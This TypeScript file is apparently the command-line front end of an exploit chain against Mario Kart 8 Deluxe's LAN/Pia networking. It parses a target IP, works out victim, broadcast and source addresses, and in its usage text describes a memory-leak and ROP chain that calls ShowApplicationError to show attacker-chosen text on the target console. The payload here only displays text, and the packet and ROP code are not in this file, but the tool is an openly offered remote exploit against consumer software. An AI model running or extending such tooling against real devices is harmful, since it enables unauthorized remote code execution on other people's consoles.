import {
  DEFAULT_ACK_TIMEOUT_MS,
  DEFAULT_BROWSE_ATTEMPTS,
  DEFAULT_BROWSE_PORT,
  DEFAULT_CREATION_GAP_MS,
  DEFAULT_CREATIONS,
  DEFAULT_ECHO_ATTEMPTS,
  DEFAULT_ECHO_TIMEOUT_MS,
  DEFAULT_FILL_CYCLES,
  DEFAULT_FILL_RETRIES,
  DEFAULT_N1_ATTEMPTS,
  DEFAULT_PIA_PORT,
  DEFAULT_PIA_TICK_MS,
  DEFAULT_PORT_A,
  DEFAULT_PORT_B,
  DEFAULT_PROBE_ATTEMPTS,
  DEFAULT_PROBE_TIMEOUT_MS,
  DEFAULT_TARGET,
  DEFAULT_TEXT,
  DEFAULT_TIMEOUT_MS,
  DEFAULT_TYPE3_TIMEOUT_MS,
  DEFAULT_WAIT_MS,
  MAX_DISPLAY_TEXT_BYTES
} from "./core/constants.ts";
import { assumeSlash24Broadcast, isLoopbackIpv4, parseIpv4 } from "./core/ipv4.ts";
import { detectLocalLanInterface, findInterfaceByAddress, findInterfaceContainingAddress } from "./core/localnet.ts";
import type { BrowseHostConnectionInfo } from "./core/wire.ts";
import { validateAsciiText } from "./core/error_arg.ts";
import { DEFAULT_VERSION_SELECTOR, resolveVersionSelector, type VersionSelector } from "./versions/index.ts";

/** User-facing CLI options (intentionally small; network/timing values are auto/default). */
export interface ParsedCliOptions {
  version: VersionSelector;
  listVersions: boolean;
  targetHost: string;
  text: string;
  verbose: boolean;
  help: boolean;
}

/** Internal resolved options consumed by the exploit profiles. */
export interface ResolvedExploitOptions {
  version: VersionSelector;
  targetHost: string;
  browsePort: number;
  piaPort: number;
  victimLanIp: string;
  broadcastIp: string;
  sourceIp: string;
  portA: number;
  portB: number;
  text: string;
  timeoutMs: number;
  type3TimeoutMs: number;
  n1Attempts: number;
  waitMs: number;
  browseAttempts: number;
  piaTickMs: number;
  creations: number;
  creationGapMs: number;
  ackTimeoutMs: number;
  fillRetries: number;
  echoTimeoutMs: number;
  echoAttempts: number;
  fillCycles: number;
  probeAttempts: number;
  probeTimeoutMs: number;
  verbose: boolean;
  warnings: string[];
  /** Host connection ID parsed from the 0x551 UDP :30000 browse reply (populated by deriveKPia). */
  browseHostConnectionId?: BrowseHostConnectionInfo;
}

export const USAGE = `MK8DX LAN/Pia exploit chain (version profiles: 3.0.4 / 3.0.5 / 4.0.0 / 4.0.1 / auto)

Usage:
  npm run exploit -- --target <ipv4> [options]                 # default auto + clean-return display
  npm run exploit -- --version auto --target <ipv4> [options]
  npm run exploit -- --version 4.0.1 --target <ipv4> [options]
  npm run exploit -- --version 4.0.0 --target <ipv4> [options]
  npm run exploit -- --version 3.0.5 --target <ipv4> [options]
  npm run exploit -- --version 3.0.4 --target <ipv4> [options]
  node src/cli.ts [options]

Profiles:
  --version <id>              Target game version profile: auto (default), 4.0.1, 4.0.0, 3.0.5 or 3.0.4
                              Aliases: v401 / 401, v400 / 400, v305 / 305, v304 / 304.
                              auto: K_pia -> post-K_pia probe hint -> W leak -> L-5 v3 leak or Chain A leak ->
                              fail-closed vptr low12 selection (0x560 -> unified v3 3.0.4/3.0.5,
                              0x580 -> 4.0.0, 0x620 -> 4.0.1). Unknown/misaligned leaks abort before ROP.
                              Switch 2 backwards-compatible layout is detected from main_base and uses the
                              compatible sdk_base delta automatically.
  --profile <id>              Alias for --version
  --list-versions             Print supported version profiles (including auto) and exit

Display behavior:
  Default (always)            Clean-return custom-text display. v3 stages ApplicationErrorArg via V3-A
                              clean-write packets then calls ShowApplicationError via V3-B; v4 stages chunks
                              via N-1/L-3 rounds and calls ShowApplicationError through the call trampoline.
                              The Error applet blocks while open; after dismissal the game resumes normal
                              update. Max ${MAX_DISPLAY_TEXT_BYTES} ASCII text bytes.

Options:
  --target <ipv4>             Destination UDP host (default: ${DEFAULT_TARGET} for Ryujinx loopback).
                              Non-loopback targets: victim LAN IP defaults to the target and source IP is
                              auto-detected from the local LAN interface; broadcast is derived from the subnet.
  --text <ascii>              Dialog/full-screen payload text (default: ${JSON.stringify(DEFAULT_TEXT)}; max ${MAX_DISPLAY_TEXT_BYTES} ASCII bytes)
  --payload <ascii>           Alias for --text
  -v, --verbose               Verbose packet/decrypt logging
  -h, --help                  Show this help
`;

function parseIpOption(raw: string): string {
  parseIpv4(raw);
  return raw.trim();
}

/**
 * Clean-return display text budget (no network): ASCII text <= 36 bytes
 * (ApplicationErrorArg dialog+fullscreen staging for v3 and v4).
 */
export function validateDisplayTextBudget(options: { text: string }): void {
  const textBytes = validateAsciiText(options.text);
  if (textBytes.length > MAX_DISPLAY_TEXT_BYTES) {
    throw new Error(
      `Clean-return display supports at most ${MAX_DISPLAY_TEXT_BYTES} ASCII bytes ` +
        `(staged ApplicationErrorArg dialog + fullscreen budget), got ${textBytes.length}`
    );
  }
}

export function parseCliArgs(argv: string[]): ParsedCliOptions {
  const options: ParsedCliOptions = {
    version: DEFAULT_VERSION_SELECTOR,
    listVersions: false,
    targetHost: DEFAULT_TARGET,
    text: DEFAULT_TEXT,
    verbose: false,
    help: false
  };

  let index = 0;
  while (index < argv.length) {
    const arg = argv[index];
    if (!arg.startsWith("-")) {
      throw new Error(`Unexpected positional argument ${JSON.stringify(arg)}; use --text for the payload string`);
    }

    let name = arg;
    let inlineValue: string | undefined;
    const eq = arg.indexOf("=");
    if (eq >= 0) {
      name = arg.slice(0, eq);
      inlineValue = arg.slice(eq + 1);
    }
    const takeValue = (): string => {
      if (inlineValue !== undefined) {
        return inlineValue;
      }
      index += 1;
      if (index >= argv.length) {
        throw new Error(`Option ${name} requires a value`);
      }
      return argv[index];
    };
    const rejectInlineValue = (): void => {
      if (inlineValue !== undefined) {
        throw new Error(`Option ${name} does not take a value`);
      }
    };

    switch (name) {
      case "--version":
      case "--profile":
        options.version = resolveVersionSelector(takeValue());
        break;
      case "--list-versions":
        rejectInlineValue();
        options.listVersions = true;
        break;
      case "--target":
        options.targetHost = parseIpOption(takeValue());
        break;
      case "--text":
      case "--payload":
        options.text = takeValue();
        validateAsciiText(options.text);
        break;
      case "--verbose":
      case "-v":
        rejectInlineValue();
        options.verbose = true;
        break;
      case "--help":
      case "-h":
        rejectInlineValue();
        options.help = true;
        break;
      default:
        throw new Error(`Unknown option: ${name}\n\n${USAGE}`);
    }
    index += 1;
  }

  validateDisplayTextBudget(options);
  return options;
}

export function resolveOptions(parsed: ParsedCliOptions): ResolvedExploitOptions {
  validateDisplayTextBudget(parsed);
  const warnings: string[] = [];

  let victimLanIp: string;
  if (!isLoopbackIpv4(parsed.targetHost)) {
    victimLanIp = parsed.targetHost;
    warnings.push(`Non-loopback target; using target ${victimLanIp} as victim LAN IP`);
  } else {
    const local = detectLocalLanInterface();
    if (!local) {
      throw new Error(
        "Could not auto-detect a non-internal IPv4 interface for the victim LAN IP. " +
          "Use a non-loopback --target or ensure a local LAN interface is up."
      );
    }
    victimLanIp = local.address;
    warnings.push(`Auto-detected victim LAN IP ${victimLanIp} from interface ${local.name} (netmask ${local.netmask})`);
  }

  let broadcastIp: string;
  const containingIface = findInterfaceContainingAddress(victimLanIp);
  const iface = findInterfaceByAddress(victimLanIp) ?? containingIface;
  if (iface) {
    broadcastIp = iface.broadcast;
  } else {
    broadcastIp = assumeSlash24Broadcast(victimLanIp);
    warnings.push(`No local interface matches victim LAN IP ${victimLanIp}; assuming /24 broadcast ${broadcastIp}`);
  }

  let sourceIp: string;
  if (isLoopbackIpv4(parsed.targetHost)) {
    sourceIp = "127.0.0.1";
  } else {
    const local = detectLocalLanInterface();
    if (!local) {
      throw new Error(
        "Target is not loopback and no local non-internal IPv4 was found for the source IP. " +
          "Ensure a local LAN interface is up."
      );
    }
    sourceIp = local.address;
    warnings.push(`Auto-detected source IP ${sourceIp} from interface ${local.name} (victim sees this address)`);
  }

  return {
    version: parsed.version,
    targetHost: parsed.targetHost,
    browsePort: DEFAULT_BROWSE_PORT,
    piaPort: DEFAULT_PIA_PORT,
    victimLanIp,
    broadcastIp,
    sourceIp,
    portA: DEFAULT_PORT_A,
    portB: DEFAULT_PORT_B,
    text: parsed.text,
    timeoutMs: DEFAULT_TIMEOUT_MS,
    type3TimeoutMs: DEFAULT_TYPE3_TIMEOUT_MS,
    n1Attempts: DEFAULT_N1_ATTEMPTS,
    waitMs: DEFAULT_WAIT_MS,
    browseAttempts: DEFAULT_BROWSE_ATTEMPTS,
    piaTickMs: DEFAULT_PIA_TICK_MS,
    creations: DEFAULT_CREATIONS,
    creationGapMs: DEFAULT_CREATION_GAP_MS,
    ackTimeoutMs: DEFAULT_ACK_TIMEOUT_MS,
    fillRetries: DEFAULT_FILL_RETRIES,
    echoTimeoutMs: DEFAULT_ECHO_TIMEOUT_MS,
    echoAttempts: DEFAULT_ECHO_ATTEMPTS,
    fillCycles: DEFAULT_FILL_CYCLES,
    probeAttempts: DEFAULT_PROBE_ATTEMPTS,
    probeTimeoutMs: DEFAULT_PROBE_TIMEOUT_MS,
    verbose: parsed.verbose,
    warnings
  };
}
